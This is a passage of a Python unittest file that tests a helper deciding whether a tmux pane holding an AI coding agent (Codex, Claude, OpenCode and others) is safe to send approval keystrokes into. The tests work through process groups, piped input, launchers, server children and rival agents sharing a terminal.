        group = {"pgid": "700", "tpgid": "700", "stdin": "socket:[1]"}
        self.assertTrue(self.press(self.agent(700, "codex") + servers,
                                   {700: {"tpgid": "700"}, 710: group, 711: group}))
        # Whatever a process waiting for its input is called on each system.
        for state in ("S+", "Ss+", "R+", "I+", "D+", "U+", "Sl+"):
            self.assertTrue(self.press(self.agent(700, "codex"), {700: {"stat": state}}), state)

    def test_a_pane_typed_into_together_with_others_takes_no_keys(self):
        # tmux's synchronize-panes hands what is typed into one pane of a
        # window to all of them, and the next pane may hold another agent at
        # its own prompt. It says nothing in a window with only one.
        for panes, expected in ((1, True), (2, False), (4, False)):
            self.assertIs(self.press(self.agent(700, "codex"), pane="%%3 610 %d\n%%4 999\n" % panes), expected)

    def test_a_pane_somebody_is_scrolling_takes_no_keys(self):
        # In copy mode, or any other of tmux's, the pane takes the keys
        # itself and tmux still calls them sent. A paste goes past it, to
        # the agent, without the markers around it that a key sends.
        for mode, expected in (("0", True), ("1", False), ("2", False)):
            self.assertIs(self.press(self.agent(700, "codex"), pane="%3 610 1 " + mode + "\n"), expected)

    def test_an_agent_suspended_behind_another_neither_takes_keys(self):
        table = self.agent(700, "codex") + self.agent(710, "claude")
        facts = {700: {"stat": "T"}}
        for target in ((700, "codex"), (710, "claude")):
            self.assertFalse(self.press(table, facts, target), target)
        # Two of the same tool are two agents as well.
        table = self.agent(700, "codex") + self.agent(710, "codex")
        for pid in (700, 710):
            self.assertFalse(self.press(table, facts, (pid, "codex")), pid)

    def test_a_stopped_agent_takes_no_keys(self):
        # Its group may still be the terminal's, as after a kill -STOP.
        for state in ("T", "T+", "t+", "Z+", "X", "?", ""):
            self.assertFalse(self.press(self.agent(700, "codex"), {700: {"stat": state or "''"}}), state)

    def test_an_agent_in_the_background_takes_no_keys(self):
        # The shell has the terminal, and would run what is typed.
        self.assertFalse(self.press(self.agent(700, "codex"), {700: {"tpgid": "610", "stat": "S"}}))
        self.assertFalse(self.press(self.agent(700, "codex"), {700: {"tpgid": "-1", "stat": "S"}}))
        self.assertFalse(self.press(self.agent(700, "codex"), {700: {"pgid": "0", "tpgid": "0", "stat": "S"}}))

    def test_an_agent_started_by_another_neither_takes_keys(self):
        # In front together: the foreground test alone passes both.
        table = self.agent(700, "claude") + self.agent(710, "codex", ppid=700)
        facts = {700: {"tpgid": "700"}, 710: {"pgid": "700", "tpgid": "700", "stat": "S+"}}
        for target in ((700, "claude"), (710, "codex")):
            self.assertFalse(self.press(table, facts, target), target)
        # Started through something else, or by an agent of the same tool
        # that had been running a while.
        table = (self.agent(700, "claude") + "  705 700 %d a pts/2 sh sh -c codex\n" % self.ME
                 + self.agent(710, "codex", ppid=705))
        through = dict(facts)
        through[705] = facts[710]
        for target in ((700, "claude"), (710, "codex")):
            self.assertFalse(self.press(table, through, target), target)
        table = self.agent(700, "claude") + self.agent(710, "claude", ppid=700)
        for pid in (700, 710):
            self.assertFalse(self.press(table, facts, (pid, "claude"),
                                        started={700: 1000.0, 710: 1100.0}), pid)

    def test_a_launcher_and_the_agent_it_starts_are_one(self):
        # A launcher goes by its tool's name too, and starts the real
        # program as soon as it runs itself.
        table = self.agent(700, "codex", "/usr/local/bin/codex") + self.agent(710, "codex", ppid=700)
        facts = {700: {"tpgid": "700"}, 710: {"pgid": "700", "tpgid": "700", "stat": "S+"}}
        together = {700: 1000.0, 710: 1000.4}
        for pid in (700, 710):
            self.assertTrue(self.press(table, facts, (pid, "codex"), started=together), pid)
        # Proved, not assumed: when they started must be known, one must be
        # the other's own child, and both in one group.
        for started in ({}, {700: 1000.0}, {710: 1000.0}, {700: 1010.0, 710: 1000.0}):
            self.assertFalse(self.press(table, facts, (710, "codex"), started=started), started)
        self.assertFalse(self.press(table.replace("710 700", "710 610"), facts, (710, "codex"),
                                    started=together))
        self.assertFalse(self.press(table, {710: {"stat": "S+"}, 700: {"tpgid": "710"}},
                                    (710, "codex"), started=together))
        # A script: Linux names its process for the script, so that is a
        # launcher as above, and Darwin for what runs it, so no agent at all.
        table = self.agent(700, "codex", "node /usr/bin/codex") + self.agent(710, "codex", ppid=700)
        self.assertTrue(self.press(table, facts, (710, "codex"), started=together))

    def node(self, pid, args, ppid):
        """A process that goes by its interpreter's name, no agent's."""
        return "  %d %d %d a pts/2 node %s\n" % (pid, ppid, self.ME, args)

    def test_a_script_that_starts_an_agent_is_its_launcher_however_long_it_takes(self):
        # Linux names a script's process for the script. No agent is a shell
        # script, so one of that name only starts it: at once or after a
        # question or an update, and through whatever it likes, npm's own
        # shim above all.
        behind = {"pgid": "700", "tpgid": "700", "stat": "S+"}
        for shell in ("/bin/bash", "/bin/sh", "/bin/bash -e", "zsh"):
            wrapper = self.agent(700, "codex", shell + " /home/a/bin/codex resume")
            for started in ({}, {700: 1000.0, 710: 1009.0}, {700: 1000.0, 710: 9000.0}):
                for between in ("", "node /usr/bin/codex resume", "node /usr/bin/npx -y codex", "sh -c codex"):
                    table = wrapper + (self.node(705, between, 700) if between else "") \
                        + self.agent(710, "codex", ppid=705 if between else 700)
                    self.assertTrue(self.press(table, {700: behind, 705: behind, 710: behind},
                                               (710, "codex"), started=started), (shell, between, started))
        # With its input piped in, which the script hands on.
        table = self.agent(700, "claude", "/bin/bash /home/a/bin/claude") + self.agent(710, "claude", ppid=700)
        piped = dict(behind, stdin="pipe:[3]")
        self.assertTrue(self.press(table, {700: piped, 710: dict(piped, fds={3: ("/dev/tty", "u")})},
                                   (710, "claude")))

    def test_a_launcher_that_may_be_an_agent_must_have_acted_like_one(self):
        # A version manager's shim that stays, or node running a script of
        # the name, cannot be told from the agent itself by what it is. So
        # it must have started the other at once, handed its own input on,
        # and gone through nothing but the tool's own scripts.
        behind = {"pgid": "700", "tpgid": "700", "stat": "S+"}
        facts = dict((pid, behind) for pid in (700, 705, 710))
        together, late = {700: 1000.0, 710: 1000.6}, {700: 1000.0, 710: 1009.0}

        def through(between):
            return self.agent(700, "codex") + self.node(705, between, 700) + self.agent(710, "codex", ppid=705)
        for between in ("node /x/bin/codex.js resume", "/opt/node/bin/node /usr/bin/codex"):
            self.assertTrue(self.press(through(between), facts, (710, "codex"), started=together), between)
            for started in ({}, late):
                self.assertFalse(self.press(through(between), facts, (710, "codex"), started=started), between)
        # How an agent's own tools start something: by a shell's -c, which a
        # model can be talked into within seconds.
        for between in ("sh -c codex", "/bin/bash -lc codex", "bash --norc -c codex", "node -e codex",
                        "node /x/other.js codex", "make codex"):
            for pid in (700, 710):
                self.assertFalse(self.press(through(between), facts, (pid, "codex"), started=together), between)
        # The same for a child of its own that was given other input and
        # opened the terminal itself.
        for name in ("claude", "codex"):
            table = self.agent(700, name) + self.agent(710, name, name + " resume", ppid=700)
            inner = dict(behind, stdin="pipe:[9]", fds={3: ("/dev/tty", "u")})
            for pid in (700, 710):
                self.assertFalse(self.press(table, {700: behind, 710: inner}, (pid, name), started=together))
        # Being given a pipe as well is not being given the same one, and
        # /dev/null is what an agent's tools give whatever they start.
        table = self.agent(700, "claude") + self.agent(710, "claude", ppid=700)
        for outer, inner, expected in (("pipe:[3]", "pipe:[3]", True), ("pipe:[3]", "pipe:[9]", False),
                                       ("socket:[3]", "pipe:[3]", False), ("/dev/null", "/dev/null", False),
                                       ("", "", False)):
            both = [dict(behind, stdin=stdin, fds={3: ("/dev/tty", "u")}) for stdin in (outer, inner)]
            for pid in (700, 710):
                self.assertIs(self.press(table, {700: both[0], 710: both[1]}, (pid, "claude"),
                                         started=together), expected, (outer, inner))
        # An interpreter is no proof either: this could be the agent.
        table = self.agent(700, "codex", "node /usr/bin/codex") + self.agent(710, "codex", ppid=700)
        recorder = TmuxRecorder(ps=self.SHELL + table, facts=facts)
        with on_linux(recorder.table), mock.patch.object(helper, "run_command", recorder):
            rows = helper.on_terminal("/dev/pts/2", self.ME, 5)
        for started, expected in ((together, True), (late, False), ({}, False)):
            with mock.patch.object(helper, "process_started_at", started.get):
                self.assertIs(helper.launched(rows[700], rows[710], rows), expected)

    # An agent run as another's server: not one a person talks to. Options
    # of its own may come first, some with a value.
    SERVERS = (("codex", "codex mcp-server"), ("codex", "/opt/x/bin/codex -c model=x app-server --listen y"),
               ("codex", "codex exec --json -"), ("codex", "codex -c a=1 -c b=2 proto"),
               ("codex", "codex -m gpt-5 mcp-server"), ("codex", "codex --profile work mcp-server"),
               ("codex", "codex -s read-only app-server"), ("codex", "codex --config=model=x mcp-server"),
               ("codex", "codex --search -C /w --add-dir /x -a never exec do things"),
               ("claude", "/home/a/.local/bin/claude mcp serve"), ("claude", "claude -p hello"),
               ("claude", "claude --debug mcp serve"), ("claude", "claude --resume x1 -p hello"),
               ("claude", "claude --dangerously-skip-permissions --model opus --print"),
               ("claude", "claude --output-format stream-json --input-format stream-json --verbose"),
               ("kimi", "kimi acp"), ("kimi", "kimi -m k2 --prompt=hello"),
               ("opencode", "opencode serve --port 1"), ("opencode", "opencode --log-level debug --print-logs acp"),
               ("grok", "grok agent stdio"), ("grok", "grok -m x --always-approve agent stdio"),
               ("grok", "grok --cwd /w --single hello"),
               ("agy", "agy --print hello"), ("agy", "agy --model x --sandbox -p hello"))

    # And what reads like it and is a session with a person in it.
    TALKED_TO = (("codex", "codex -m gpt-5 fix the exec path"), ("codex", "codex --search fix exec"),
                 ("codex", "codex --profile exec"), ("codex", "codex -m gpt-5 resume exec"),
                 ("codex", "codex -- exec"), ("codex", "codex --unheard-of x mcp-server"),
                 ("claude", "claude --model opus run mkdir -p x"), ("claude", "claude --continue"),
                 ("claude", "claude --resume x1"), ("claude", "claude --model -"),
                 ("claude", "claude --allowedTools Bash(mkdir -p *) Edit"),
                 ("grok", "grok --agent agent"), ("grok", "grok --allow Bash(mkdir -p *)"),
                 ("opencode", "opencode --model serve"),
                 ("agy", "agy -i explain --print"))

    def test_a_server_child_does_not_take_the_keys_away(self):
        # Its input is a pipe or a socket, so nothing typed reaches it.
        for name, args in self.SERVERS:
            target = "claude" if name != "claude" else "codex"
            table = self.agent(700, target) + self.agent(710, name, args, ppid=700)
            for stdin in ("pipe:[12]", "socket:[34]", "/dev/null"):
                facts = {700: {"tpgid": "700"},
                         710: {"pgid": "700", "tpgid": "700", "stat": "S+", "stdin": stdin}}
                self.assertTrue(self.press(table, facts, (700, target)), (args, stdin))
                # In a group of its own too, as Codex starts its servers.
                facts[710].update(pgid="710", stat="S")
                self.assertTrue(self.press(table, facts, (700, target)), (args, stdin))
            # Both are to be proved. A server that reads the terminal could
            # take the keys, and one that cannot be asked might.
            for stdin in ("/dev/pts/2", "/dev/tty", "", "/home/a/input", "anon_inode:[x]"):
                facts[710]["stdin"] = stdin
                self.assertFalse(self.press(table, facts, (700, target)), (args, stdin))
        # And an agent that says nothing of being one, whatever it reads:
        # with its input piped in, a TUI opens the terminal itself.
        for name, args in (("codex", "codex"), ("claude", "claude --resume x"), ("codex", "codex resume exec"),
                           ("claude", "claude mcp list"), ("opencode", "opencode /serve")) + self.TALKED_TO:
            target = "claude" if name != "claude" else "codex"
            table = self.agent(700, target) + self.agent(710, name, args, ppid=700)
            facts = {700: {"tpgid": "700"}, 710: {"pgid": "700", "tpgid": "700", "stat": "S+",
                                                  "stdin": "pipe:[12]"}}
            self.assertFalse(self.press(table, facts, (700, target)), args)

    def test_a_session_is_not_taken_for_a_server(self):
        for name, args in self.TALKED_TO:
            self.assertTrue(self.press(self.agent(700, name, args), target=(700, name)), args)

    # Ways a process with its input piped in can hold the terminal and read
    # what is typed there: opened by itself as /dev/tty, or by name to read.
    READERS = ({3: ("/dev/tty", "u")}, {11: ("/dev/tty", "r")}, {4: ("/dev/pts/2", "r")},
               {1: ("pipe:[5]", "w"), 2: ("pipe:[6]", "w"), 9: ("/dev/tty", "r")})
    # And ways to hold it only to print there. Node and Bun open it again by
    # name, for both ways, for whichever of their outputs is the terminal.
    PRINTERS = ({}, {4: ("/dev/pts/2", "u")}, {4: ("/dev/pts/2", "w")}, {7: ("/dev/tty", "w")},
                {1: ("pipe:[5]", "w"), 11: ("/dev/pts/2", "u")}, {5: ("/dev/pts/9", "r")},
                {1: ("pipe:[5]", "w"), 2: ("pipe:[6]", "w")}, {1: None, 2: None, 8: ("/home/a/log", "u")})

    def test_an_agent_whose_input_is_piped_in_takes_keys_only_if_it_reads_them(self):
        # As `cat notes | claude` does: it opens the terminal for the
        # keyboard. One that did not would leave what is typed for the shell.
        for stdin in ("pipe:[4]", "/dev/null", "/home/a/notes"):
            for fds in self.READERS:
                facts = {700: {"stdin": stdin, "fds": fds}}
                self.assertTrue(self.press(self.agent(700, "claude"), facts, (700, "claude")), (stdin, fds))
                # A server says it is one, whatever it holds.
                self.assertFalse(self.press(self.agent(700, "claude", "claude -p hi"), facts, (700, "claude")))
            for fds in self.PRINTERS:
                self.assertFalse(self.press(self.agent(700, "claude"), {700: {"stdin": stdin, "fds": fds}},
                                            (700, "claude")), (stdin, fds))

    def test_a_child_that_reads_the_terminal_by_itself_is_a_rival(self):
        # Its standard input is a pipe, and what is typed still goes to it.
        # So the same tool started by the target, and even one that says it
        # is a server, is no worker of the target's while it holds that.
        for name, args in (("claude", "claude --resume x"), ("codex", "codex"), ("opencode", "opencode"),
                           ("claude", "claude mcp serve")):
            table = (self.agent(700, name) + "  705 700 %d a pts/2 sh sh -c x\n" % self.ME
                     + self.agent(710, name, args, ppid=705))
            group = {"pgid": "700", "tpgid": "700", "stat": "S+"}

            def facts(fds):
                return {700: group, 705: group, 710: dict(group, stdin="pipe:[12]", fds=fds)}
            for fds in self.READERS + ({1: None, 2: None, 4: ("/dev/pts/2", "u")},):
                self.assertFalse(self.press(table, facts(fds), (700, name)), (args, fds))
            for fds in self.PRINTERS:
                self.assertTrue(self.press(table, facts(fds), (700, name)), (args, fds))
        # Nor is the inner one's own row answered, however soon it was started:
        # the outer one reads the terminal as well.
        table = self.agent(700, "claude") + self.agent(710, "claude", "claude --resume x", ppid=700)
        self.assertFalse(self.press(table, {700: group, 710: dict(group, stdin="pipe:[1]", fds=self.READERS[0])},
                                    (710, "claude"), started={700: 1000.0, 710: 1002.0}))

    def test_lsofs_words_are_taken_for_what_they_are(self):
        said = ("p700\nf0\na \ntPIPE\nd0xab\nn\nf1\nau\ntCHR\nn/dev/ttys002\nf3\nar\ntCHR\nn/dev/tty\n"
                # A name with a line break, as lsof spells one; what is not
                # a number; and what is not known of one.
                "f4\naw\ntREG\nn/x/a\\nf0\\nn/dev/ttys002\nfcwd\na \ntDIR\nn/x\nf5\nn/dev/ttys002\n"
                "p701\nf0\nau\ntunix\nd0xcd\nn->0xef\n\n")
        for code in (0, 1):
            with on_darwin(), mock.patch.object(helper, "run_command", return_value=completed([], code, said)):
                held = helper.open_descriptors([700, 701, 702], self.ME, 5)
            self.assertEqual(held, {
                700: {0: ("pipe:0xab", "u"), 1: ("/dev/ttys002", "u"), 3: ("/dev/tty", "r"),
                      4: ("/x/a\\nf0\\nn/dev/ttys002", "w"), 5: ("/dev/ttys002", "u")},
                701: {0: ("socket:0xcd", "u")}})

    def test_one_look_says_what_all_of_them_hold(self):
        # An agent may have a dozen workers. Asked about one at a time, a
        # press would take their number in seconds on a busy Mac.
        table = self.SHELL + self.agent(700, "opencode") + "".join(
            self.agent(pid, "opencode", "/x/opencode /y/worker.js", ppid=700) for pid in range(710, 740))
        facts = dict((pid, {"pgid": "700", "tpgid": "700", "stat": "S+", "stdin": "pipe:[1]"})
                     for pid in range(710, 740))
        facts[700] = {"tpgid": "700"}
        recorder = TmuxRecorder(ps=table, panes={self.SOCKET: "%3 610\n"}, facts=facts)
        with on_darwin(), mock.patch.object(helper, "run_command", recorder), \
                mock.patch.object(helper, "tmux_socket", return_value=[(self.SOCKET, self.ME)]):
            self.assertTrue(helper.target_still_there(
                700, "opencode", {"socket": self.SOCKET, "id": "%3", "uid": self.ME}))
        self.assertEqual(len([call for call in recorder.calls if call[0] == "lsof"]), 1)

    def test_an_agents_own_workers_do_not_take_its_keys_away(self):
        # OpenCode runs its language servers with its own program, and those
        # may run more. The same name, started by it, and no terminal.
        table = (self.agent(700, "opencode")
                 + self.agent(710, "opencode", "/x/opencode /y/language-server --stdio", ppid=700)
                 + self.agent(711, "opencode", "/x/opencode /y/worker.js", ppid=710))
        worker = {"pgid": "700", "tpgid": "700", "stat": "S+", "stdin": "pipe:[12]"}
        facts = {700: {"tpgid": "700"}, 710: dict(worker), 711: dict(worker)}
        self.assertTrue(self.press(table, facts, (700, "opencode")))
        # One that is not its own, or that reads the terminal, is another.
        self.assertFalse(self.press(table.replace("711 710", "711 610"), facts, (700, "opencode")))
        facts[711]["stdin"] = "/dev/pts/2"
        self.assertFalse(self.press(table, facts, (700, "opencode")))

    def test_a_worker_the_row_names_stands_for_its_agent(self):
        # OpenCode's and the Kimi family's rows carry the newest process of
        # that name in their directory. OpenCode runs its language servers
        # with its own program, so that can be one of those.
        table = (self.agent(700, "opencode")
                 + self.agent(710, "opencode", "/x/opencode run /y/pyright.js --stdio", ppid=700)
                 + self.agent(711, "opencode", "/x/opencode /y/worker.js", ppid=710))
        worker = {"pgid": "700", "tpgid": "700", "stat": "S+", "stdin": "pipe:[12]"}
        facts = {700: {"tpgid": "700"}, 710: dict(worker), 711: dict(worker)}
        for pid in (700, 710, 711):
            self.assertTrue(self.press(table, facts, (pid, "opencode")), pid)
        # Its agent is then held to all of it: in front, and alone.
        for spoil in ({"stat": "T"}, {"tpgid": "610", "stat": "S"}, {"stdin": "/dev/pts/9"}):
            spoiled = dict(facts)
            spoiled[700] = dict(facts[700], **spoil)
            self.assertFalse(self.press(table, spoiled, (711, "opencode")), spoil)
        self.assertFalse(self.press(table + self.agent(720, "claude"), facts, (711, "opencode")))
        # With no agent of that name above it on the terminal, it is alone
        # with nobody to stand for.
        self.assertFalse(self.press(table.replace("710 700", "710 610"), facts, (711, "opencode")))
        # Every other tool's row names its own process, by a record or a
        # file it holds, so a child that reads no terminal is a session of
        # its own, and the prompt in the pane is another's.
        for name in ("claude", "codex", "grok", "agy"):
            table = self.agent(700, name) + self.agent(710, name, name + " --input-format stream-json",
                                                      ppid=700)
            self.assertFalse(self.press(table, {700: facts[700], 710: worker}, (710, name)), name)
            self.assertTrue(self.press(table, {700: facts[700], 710: worker}, (700, name)), name)

    def test_a_service_the_row_names_stands_for_the_agent_that_started_it(self):
        # OpenCode 2's TUI starts its background service from the project's
        # directory and off its terminal, so there that is the newest
        # process of the name.
        service = "  720 700 %d a ? opencode opencode serve --service\n" % self.ME
        table = self.agent(700, "opencode") + service
        facts = {700: {"tpgid": "700"}, 720: {"stdin": "/dev/null", "stat": "Ss", "tpgid": "-1", "sess": "720"}}
        self.assertTrue(self.press(table, facts, (720, "opencode")))
        # Still only into an agent in front and alone.
        for spoil in ({"stat": "T"}, {"tpgid": "610", "stat": "S"}):
            self.assertFalse(self.press(table, {700: dict(facts[700], **spoil), 720: facts[720]},
                                        (720, "opencode")), spoil)
        self.assertFalse(self.press(table + self.agent(730, "codex"), facts, (720, "opencode")))
        # The TUI that started it has gone, and another program has the pane,
        # or another agent, or it is somebody else's.
        for other in (service.replace("720 700", "720 1"), service.replace("720 700", "720 610")):
            self.assertFalse(self.press(self.agent(700, "opencode") + other, facts, (720, "opencode")))
        self.assertFalse(self.press(self.agent(700, "claude") + service, facts, (720, "opencode")))
        self.assertFalse(self.press(self.agent(700, "opencode") + service.replace(
            " %d a ?" % self.ME, " %d a ?" % (self.ME + 1)), facts, (720, "opencode")))
        # Under another name, or for a tool whose rows name their own process.
        self.assertFalse(self.press(table, facts, (720, "kimi")))
        for name in ("claude", "codex", "grok", "agy"):
            table = self.agent(700, name) + service.replace("opencode opencode", "%s %s" % (name, name))
            self.assertFalse(self.press(table, facts, (720, name)), name)

    def test_a_server_takes_no_keys_itself(self):
        # It can have a session and so a row, and its pane is the pane of
        # the agent that started it: the keys would answer that one.
        for name, args in self.SERVERS:
            parent = "claude" if name != "claude" else "codex"
            table = self.agent(700, parent) + self.agent(710, name, args, ppid=700)
            for stdin in ("pipe:[12]", "/dev/null", "/dev/pts/2"):
                facts = {700: {"tpgid": "700"},
                         710: {"pgid": "700", "tpgid": "700", "stat": "S+", "stdin": stdin}}
                self.assertFalse(self.press(table, facts, (710, name)), (args, stdin))
        # Alone in front it is still not a person's: what is pasted would
        # wait for the shell.
        self.assertFalse(self.press(self.agent(700, "codex", "codex exec do things")))
        # Whatever it says of itself, it must read this very terminal.
        for stdin in ("pipe:[12]", "socket:[3]", "/dev/null", "/dev/pts/9", "/dev/ttys004", ""):
            self.assertFalse(self.press(self.agent(700, "codex"), {700: {"stdin": stdin}}), stdin)
        self.assertTrue(self.press(self.agent(700, "codex"), {700: {"stdin": "/dev/tty"}}))

    def shipped(self, table, facts=None, **options):
        """{pid: whether it names a pane} of the agents in a snapshot, the
        same on both systems, or this fails."""
        table, answers = self.SHELL + table, []
        for system, patched in on_each_system(FakeTable(table, facts)):
            runner = FakeRunner(ps=table, panes={self.SOCKET: "%3 610\n"}, facts=facts, capture="Allow?\n")
            with self.subTest(system=system), patched, mock.patch.object(helper, "run_command", runner), \
                    mock.patch.object(helper, "tmux_sockets", return_value=[(self.SOCKET, self.ME)]), \
                    mock.patch.object(helper, "process_cwd", return_value="/w"), \
                    mock.patch.object(helper, "held_files", return_value=([], "read", 0)):
                self.found = helper.agent_processes([], **options)
            for each in self.found:
                self.assertIn(each["pane"], (None, {"socket": self.SOCKET, "id": "%3"}))
            answers.append(dict((each["pid"], each["pane"] is not None) for each in self.found))
        self.assertEqual(answers[0], answers[1])
        return answers[0]

    def server(self, pid, args, ppid=700):
        """An agent's process with no terminal, in a session of its own."""
        return "  %d %d %d a ? %s %s\n" % (pid, ppid, self.ME, args.split()[0], args)

    OFF_THE_TERMINAL = {"stdin": "/dev/null", "stat": "Ss", "tpgid": "-1", "sess": "9"}

    def test_a_row_no_key_could_reach_names_no_pane(self):
        # Codex runs its sessions in a server in the background, which is
        # the process their rows name: it holds their files, has no terminal
        # and was started by the program that does. Every key for such a row
        # is refused, so a pane beside it only made the Mac offer Approve,
        # Deny and Reply, and then do nothing.
        table = self.agent(700, "codex") + self.server(720, "codex app-server --listen unix:// --managed-daemon")
        self.assertEqual(self.shipped(table), {700: True, 720: False})
        # Nor one on the terminal that only says it is a server.
        for name, args in self.SERVERS:
            parent = "claude" if name != "claude" else "codex"
            table = self.agent(700, parent) + self.agent(710, name, args, ppid=700)
            self.assertEqual(self.shipped(table), {700: True, 710: False}, args)
        self.assertEqual(self.shipped(self.agent(700, "claude", "claude -p hello")), {700: False})
        # Nor one on another terminal inside the pane, as under `script`.
        inside = self.agent(700, "claude").replace("pts/2", "pts/7")
        self.assertEqual(self.shipped(inside), {700: False})
        for name, args in self.TALKED_TO:
            self.assertEqual(self.shipped(self.agent(700, name, args)), {700: True}, args)

    def test_a_codex_server_says_that_it_can_be_answered_through(self):
        # By name, so that the Mac offers Approve without a pane only where
        # this helper can answer without one. No other process ever says so.
        def marked(*lines, **options):
            """Which of these processes' records say so."""
            self.shipped("".join(lines), **options)
            self.assertFalse([each for each in self.found if each.get("server", True) is not True])
            return [each["pid"] for each in self.found if "server" in each]
        mine = {"owners": {self.ME}}
        for args in ("codex app-server --listen unix:// --analytics-default-enabled --managed-daemon",
                     "/home/a/x/bin/codex app-server --remote-control --listen unix:// -c features.x=true",
                     "codex app-server --listen=unix://", "codex -c model=x --search app-server --listen unix://"):
            table = (self.agent(700, "codex"), self.server(720, args))
            self.assertEqual(marked(*table, **mine), [720], args)
            self.assertIsNone([each for each in self.found if each["pid"] == 720][0]["pane"])
        for args in ("codex", "codex app-server", "codex app-server --managed-daemon", "codex app-server --stdio",
                     # Reached by a pipe, by a port, or by another socket.
                     "codex app-server --listen stdio://", "codex app-server --listen ws://127.0.0.1:4500",
                     "codex app-server --listen unix:///w/codex.sock", "codex app-server --listen=unix://x",
                     "codex app-server --listen off", "codex app-server --listen",
                     # What sees to the server, or passes on to it.
                     "codex app-server daemon pid-update-loop", "codex app-server proxy",
                     # Not that subcommand at all.
                     "codex mcp-server --listen unix://", "codex exec app-server --listen unix://",
                     "codex explain app-server --listen unix://", "codex -- app-server --listen unix://",
                     "claude app-server --listen unix://", "claude -p app-server --listen unix://"):
            self.assertEqual(marked(self.server(720, args), **mine), [], args)
        # Setup's probe lists everybody's processes, also of users who have no
        # home here for this helper to answer in.
        table = self.server(720, "codex app-server --listen unix://")
        self.assertEqual(marked(table, screens=False), [])
        self.assertEqual(marked(table, screens=False, first={self.ME}), [720])
        self.assertEqual(marked(table, screens=False, first={self.ME + 1}), [])

    def test_a_row_that_stands_for_another_process_keeps_its_pane(self):
        # OpenCode's and the Kimi family's rows name the newest process of
        # the name in their directory, which stands for the one above it
        # that reads the terminal, when there is one.
        service = self.server(720, "opencode serve --service")
        worker = self.agent(710, "opencode", "/x/opencode run /y/pyright.js --stdio", ppid=700)
        self.assertEqual(self.shipped(self.agent(700, "opencode") + worker + service),
                         {700: True, 710: True, 720: True})
        self.assertEqual(self.shipped(self.agent(700, "claude") + service), {700: True, 720: False})
        self.assertEqual(self.shipped(self.agent(700, "opencode", "opencode serve")), {700: False})

    def test_a_row_names_the_agent_it_was_started_by(self):
        # Two agents in one pane take each other's keys, and the Mac offers
        # none for either. A launcher and its agent, or an agent and its
        # worker, are one, and only the whole table tells: what is between
        # them is no agent and has no row.
        table = (self.agent(700, "codex") + self.node(705, "node /usr/bin/codex", 700) + self.agent(710, "codex", ppid=705)
                 + self.agent(720, "claude") + self.agent(730, "opencode", ppid=720)
                 + self.agent(731, "opencode", "opencode /y/worker.js", ppid=730))
        self.shipped(table)
        self.assertEqual(dict((each["pid"], each.get("agent_above", "none")) for each in self.found),
                         {700: "none", 710: 700, 720: "none", 730: 720, 731: 730})

    def test_a_circle_of_parents_ends(self):
        # A table is read over a moment in which pids can be used again.
        parents = {1: 0, 700: 701, 701: 700, 710: 711, 711: 710}
        self.assertEqual(helper.agent_above(700, {701: {}}, parents), 701)
        self.assertIsNone(helper.agent_above(710, {700: {}}, parents))
        self.assertIsNone(helper.agent_above(1, {700: {}}, parents))

    def test_agys_screen_is_read_whether_or_not_keys_could_reach_it(self):
        # It shows a prompt the Mac tells the person of, wherever they then
        # have to answer it.
        for table in (self.agent(700, "agy"), self.agent(700, "agy").replace("pts/2", "pts/7")):
            self.shipped(table)
            self.assertEqual([each["screen"] for each in self.found], ["Allow?"])

    def test_the_probe_says_which_pane_everything_is_in(self):
        # Setup counts the sessions outside tmux by it, and none of these is.
        table = (self.agent(700, "codex") + self.server(720, "codex app-server --managed-daemon")
                 + self.agent(710, "claude", "claude mcp serve", ppid=700))
        self.assertEqual(self.shipped(table, screens=False), {700: True, 710: True, 720: True})

    def test_no_pane_is_left_off_where_a_press_could_be_let_through(self):
        group = {"pgid": "700", "tpgid": "700", "stat": "S+"}
        piped = dict(group, stdin="pipe:[1]")
        tables = [(self.agent(700, name, args), {}) for name, args in self.TALKED_TO + self.SERVERS]
        tables += [
            (self.agent(700, "codex") + self.server(720, "codex app-server"), {720: self.OFF_THE_TERMINAL}),
            (self.agent(700, "opencode") + self.server(720, "opencode serve"), {720: self.OFF_THE_TERMINAL}),
            (self.agent(700, "claude") + self.server(720, "opencode serve"), {720: self.OFF_THE_TERMINAL}),
            (self.agent(700, "kimi") + self.agent(710, "kimi", "kimi --worker", ppid=700), {700: group, 710: piped}),
            (self.agent(700, "claude").replace("pts/2", "pts/7"), {}),
            (self.agent(700, "claude") + self.agent(710, "codex", "codex mcp-server", ppid=700),
             {700: group, 710: piped})]
        for table, facts in tables:
            named = self.shipped(table, facts)
            taken = dict((each["pid"], self.press(table, facts, (each["pid"], each["comm"])))
                         for each in self.found)
            self.assertFalse([pid for pid in named if taken[pid] and not named[pid]], table)
            # And here, where nothing is stopped or shared, no row offers
            # what a press would not do.
            self.assertEqual(taken, named, table)

    def test_a_programs_file_name_changes_nothing_on_the_terminal(self):
        # What an agent runs there may be named to make a second row, and a
        # row can say of any process that it is stopped or behind another.
        table = self.agent(700, "codex") + "  710 700 %d a pts/2 tool ./tool\n" % self.ME
        group = {"pgid": "700", "tpgid": "700", "stat": "S+"}
        for name in ("\n700 1 1 1 1 0 T", "\n711 1 1 1 1 0 S", "x"):
            self.assertTrue(self.press(table, {700: group, 710: dict(group, ucomm=name)}), name)

    def test_an_agent_that_has_ended_is_no_rival(self):
        table = self.agent(700, "codex") + self.agent(710, "claude", ppid=700)
        self.assertTrue(self.press(table, {700: {"tpgid": "700"}, 710: {"stat": "Z", "pgid": "710",
                                                                        "tpgid": "700"}}))

    def test_a_containers_terminal_of_the_same_number_is_another(self):
        # Each devpts has its own pts/2, and ps -t shows both. Only one
        # session can have a terminal, so another session's is not this one.
        table = self.agent(700, "codex") + self.agent(9000, "claude", ppid=8999)
        facts = {610: {"sess": "610"}, 700: {"sess": "610", "tpgid": "700"}, 9000: {"sess": "8999"}}
        self.assertTrue(self.press(table, facts))
        facts[9000]["sess"] = "610"
        self.assertFalse(self.press(table, facts))

    def test_whatever_cannot_be_told_presses_nothing(self):
        pane = {"socket": self.SOCKET, "id": "%3", "uid": self.ME}
        table = self.SHELL + self.agent(700, "codex") + self.agent(710, "claude", "claude mcp serve", ppid=700)
        facts = {700: {"tpgid": "700"}, 710: {"pgid": "700", "tpgid": "700", "stdin": "pipe:[1]"}}

        def pressed(system, patched, spoil=lambda argv, answer: answer, link=None):
            recorder = TmuxRecorder(ps=table, panes={self.SOCKET: "%3 610\n"}, facts=facts)
            with patched, mock.patch.object(helper, "tmux_socket", return_value=[(self.SOCKET, self.ME)]), \
                    mock.patch.object(helper, "run_command",
                                      lambda argv, **options: spoil(argv, recorder(argv, **options))):
                return helper.target_still_there(700, "codex", dict(pane))

        def fails(argv, answer):
